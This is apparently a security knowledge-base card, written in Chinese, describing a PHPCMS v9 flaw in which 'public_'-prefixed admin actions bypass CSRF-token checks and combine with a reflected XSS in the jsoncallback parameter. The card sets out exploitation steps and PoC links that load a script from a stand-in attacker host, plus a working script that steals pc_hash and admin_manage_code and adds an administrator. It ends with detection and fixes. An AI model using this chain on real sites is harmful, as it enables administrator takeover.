---
id: web-generic-csrf-phpcms-public-prefix-pchash-bypass-xss-csrf-admin-add
title: PHPCMS v9 后台 public_ 前缀动作跳过 pc_hash 校验：plugin 模块 jsoncallback 反射型 XSS 窃取 token 后 CSRF 添加管理员
type: scenario
domain: web
path: web/generic/csrf
technique: phpcms-admin-public-prefix-pchash-bypass-xss-csrf-admin-add
tags:
- php
- phpcms
- cms
- csrf
- xss
- reflected
- token-bypass
- pc-hash
- admin-panel
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1509
  verified_at: '2026-12-22T06:28:54+08:00'
  notes: 已对照原文正文核对：后台 check_priv/check_hash 对 public_ 前缀 a 直接放行、plugin 的 public_appcenter_ajx_detail 中 jsoncallback 原样输出、同源 XHR 读 pc_hash 与 admin_manage_code 后 POST 加管理员均与原文一致；原图未落盘未逐图核对，未复跑
url: /docs/web/generic/csrf/web-generic-csrf-phpcms-public-prefix-pchash-bypass-xss-csrf-admin-add/
draft: false
kb_aliases:
- PHPCMS 后台 CSRF 绕过
- public_ 前缀跳过 pc_hash
- check_hash public_ 校验绕过
- public_appcenter_ajx_detail 反射型 XSS
- jsoncallback 反射型 XSS
- admin_manage_code CSRF 添加管理员
- PHPCMS 反射型 XSS 加管理员
---

## 一句话结论

PHPCMS v9 后台基类 `admin.class.php` 在 `check_priv()` 和 `check_hash()` 中都对 `$_GET['a']` 以 `public_` 开头的 action 直接返回 true，即这类动作既不查模块权限也不校验 `pc_hash`（后台 CSRF token）；而 `admin/plugin.php` 的 `public_appcenter_ajx_detail` 又把 `$_GET['jsoncallback']` 原样拼进响应形成反射型 XSS。攻击者只需让已登录后台的用户打开一条 `public_` 前缀的恶意链接，同源 JS 就能用同步 XHR 从 `/index.php?m=admin` 读出 `pc_hash`、从 `admin_manage&a=add` 页面读出 `admin_manage_code`，再带上这两个值 POST 添加管理员，实现 CSRF 接管后台。

## 原理

- **后台路由的两道校验被同一个前缀绕过**：后台控制器统一在构造函数里依次调用 `check_priv()`（模块/动作权限）与 `check_hash()`（校验 URL/表单里的 `pc_hash`，相当于每会话随机 CSRF token）。两处都有同一段分支：`$_GET['a']` 以 `public_` 开头就直接 `return true`。因此任何名字以 `public_` 开头的后台方法天然免权限检查、免 `pc_hash` 校验，成为可用“裸链接”投递给已登录管理员的 CSRF 入口（原文指出仍会校验后台登录/权限上下文，所以只能攻击后台用户）。
- **为什么这条分支能解开 XSS 悖论**：正常后台链接必须带 `pc_hash`，攻击者事先不知道它；若 XSS 端点不是 `public_` 前缀，攻击者根本没法构造一条能过 `check_hash` 的钓鱼链接。`public_` 豁免让链接可以直接打开，而打开后执行在后台同源上下文的 JS 又能反过来读取 `pc_hash`，于是“先有 token 才能触发 XSS、触发 XSS 才能拿 token”的死循环被打通。
- **反射型 XSS 点**：`phpcms/modules/admin/plugin.php::public_appcenter_ajx_detail()` 第 409 行取远程内容，第 411 行把 `$_GET['jsoncallback']` 连同取回的内容一起输出到页面，未做 `htmlspecialchars` 或回调名白名单。响应为 HTML，`jsoncallback=<script src=...></script>` 会直接在后台域名下执行外部脚本。
- **同源读 token 完成 CSRF**：脚本在管理员浏览器、后台源内运行，可自由读取同源响应：
  1. `GET /index.php?m=admin` 的页面 JS 中带有 `pc_hash = 'xxxx'`，用正则 `/pc_hash = '(\S*)'/` 取出；
  2. `GET /index.php?m=admin&c=admin_manage&a=add&menuid=54&pc_hash=<pc_hash>` 的添加管理员表单里有隐藏字段 `id="admin_manage_code"`，用 `/value="(\S*)" id="admin_manage_code"/` 取出；
  3. 把 `pc_hash` 与现取的 `admin_manage_code` 一起塞进 `info[...]` 表单字段 POST 到 `admin_manage&a=add`，服务端视为合法后台操作，新建管理员。
- **为什么能加管理员**：`pc_hash` 校验通过 + `admin_manage_code` 是页面内二次校验值，但两者都只是页面文本，同源 XSS 可以现读现用；受害管理员本人的会话 Cookie 随请求自动携带，攻击者无需知道其密码。
- **旧版 Chrome XSS Auditor 变体**：在 `jsoncallback` 开头塞 `<br>` 与若干 `%00` 再跟 `<script src=...>`，原文称可绕过当时最新 Chrome 的 XSS Auditor 拦截。

## 触发条件

- 目标为 PHPCMS v9 后台（原文测试路径为 `phpcms_v9.6.3_GBK`；不同小版本 action 名/隐藏字段可能略有差异，利用前需核对目标代码）。
- 受害者是已登录的后台用户，且其角色可访问 plugin 模块（原文：仍会校验后台权限，只能攻击后台用户）。
- 攻击者能把链接投递给受害者（原文：投稿或其它可能的方式，可用短域名）。
- 要添加管理员时，受害者账号可打开 `admin_manage&a=add` 页面（能读到 `admin_manage_code`）。
- 若浏览器开启 XSS Auditor 类过滤，需使用 `<br>` + NUL 填充变体；服务端未对 `jsoncallback` 做回调名白名单。

## 利用步骤

1. 准备 `2.js`，放到攻击者可控主机；在链接的 `jsoncallback` 参数中注入 `<script src=http://attacker/2.js></script>`。
2. 受害者管理员打开链接后，脚本在后台同源执行。
3. 脚本同步 XHR 请求 `/index.php?m=admin`，正则取出 `pc_hash`。
4. 用 `pc_hash` 请求 `admin_manage&a=add` 页面，正则取出 `admin_manage_code`。
5. 带 `info[username]/info[password]/info[roleid]/info[admin_manage_code]/pc_hash` 等字段 POST `m=admin&c=admin_manage&a=add`，添加管理员。
6. 用新管理员登录后台验证，或按同样思路执行其它后台操作（任意 `public_` 前缀危险动作也可被 CSRF 直接触发）。

## PoC

投递链接（`jsoncallback` 注入外部脚本）：

```text
/index.php?m=admin&c=plugin&a=public_appcenter_ajx_detail&jsoncallback=<script src=http://attacker/2.js></script>
```

旧版 Chrome XSS Auditor 绕过变体：

```text
/index.php?m=admin&c=plugin&a=public_appcenter_ajx_detail&jsoncallback=<br>%00%00%00%00%00%00%00%3Cscript%20src=http://attacker/2.js%3E%3C/script%3E
```

`2.js`（核心逻辑，同步 XHR 读 token 并 POST 加管理员）：

```javascript
var x = new XMLHttpRequest();
x.open("GET", "http://target/index.php?m=admin", false);
x.send(null);
var pc_hash = x.responseText.match(/pc_hash = '(\S*)'/)[1];

x = new XMLHttpRequest();
x.open("GET", "http://target/index.php?m=admin&c=admin_manage&a=add&menuid=54&pc_hash=" + pc_hash, false);
x.send(null);
var admin_manage_code = x.responseText.match(/value="(\S*)" id="admin_manage_code"/)[1];

var parm = "info[username]=test1234&info[password]=a123123&info[pwdconfirm]=a123123"
         + "&info[email]=1%40example.com&info[realname]=&info[roleid]=1"
         + "&info[admin_manage_code]=" + admin_manage_code
         + "&dosubmit=%CC%E1%BD%BB&pc_hash=" + pc_hash;
x = new XMLHttpRequest();
x.open("POST", "http://target/index.php?m=admin&c=admin_manage&a=add", true);
x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
x.send(parm);
```

说明：原文 `2.js` 中 `info[admin_manage_code]` 曾被写死一份再追加现取的一份（PHP 取后者），此处只保留现取的一份；`target`、邮箱为占位。成功标志为用 `test1234/a123123` 能登录后台。

## 变体与关联

- **同一前缀豁免影响所有 `public_` 动作**：除本 XSS 端点外，任何以 `public_` 开头的后台危险功能都可被 CSRF 直接触发而无需 `pc_hash`，例如 `block_admin::public_view` 的模板缓存写入并 include RCE（见 [[web-php-rce-phpcms-block-template-cache-write-include]]），以及任何 `public_` 前缀的 SQL 注入入口。
- **通用“同源 XSS 读 CSRF token”手法**：见 [[web-generic-csrf-xss-same-origin-token-iframe-bypass]]（iframe 读隐藏 token）；JSONP/HTML 回调式 token 窃取见 [[web-generic-csrf-jsonp-htmlcallback-page-source-token-extract-bypass]]。本卡的差异在于 token 不在表单隐藏域，而是先用 XHR 从后台首页 JS 变量取 `pc_hash`，再从表单取 `admin_manage_code`。
- **其它绕 `pc_hash` 的思路**：原文提到 `pc_hash` 也会返回给后台客户端（页面变量/URL），任何能读后台页面源码的手段（同源 XSS、JSONP、CSRF 回显）都能取到它；`admin_manage_code` 同理。
- **浏览器过滤绕过**：`<br>` + 连续 `%00` 填充用于打乱旧 Chrome XSS Auditor 的 `<script src>` 匹配。

## 检测与防御

- **不要把命名约定当安全边界**：`check_priv()` / `check_hash()` 不应因 `a` 以 `public_` 开头就整体放行；只对显式枚举、确实无需登录/令牌的动作（如登录、验证码、公开 ajax）做豁免，并按 `m+c+a` 精确匹配。
- **修复反射型 XSS**：`jsoncallback` 只允许合法 JS 标识符（如 `^[A-Za-z0-9_$]+$`），输出做 `htmlspecialchars`（原文修复：`echo htmlspecialchars($_GET['jsoncallback'].'('.$data.')');`）；响应头设 `Content-Type: application/json; charset=utf-8` 与 `X-Content-Type-Options: nosniff`。
- **CSRF 纵深**：所有状态变更仍强制校验绑定会话的 `pc_hash`；添加管理员等敏感操作要求重新输入当前密码或一次性 token；管理员 Cookie 加 `SameSite=Lax/Strict`、`HttpOnly`；后台页面加 CSP（`script-src 'self'`，禁止任意外域脚本 src）。
- **降低 token 可读性**：不要在后台首页 JS 里明文写 `pc_hash` 或过多会话凭据；敏感隐藏 token 与具体操作绑定并一次性失效。
- **检测**：访问日志中出现 `a=public_*` 且不带 `pc_hash`、`jsoncallback` 含 `<script`、`%00`、`<br>`、外域 URL；同一管理员会话在数秒内出现 `index.php?m=admin` → `admin_manage&a=add`（GET 页面）→ `admin_manage&a=add`（POST 新增）的异常顺序；新管理员账号与异常 Referer。
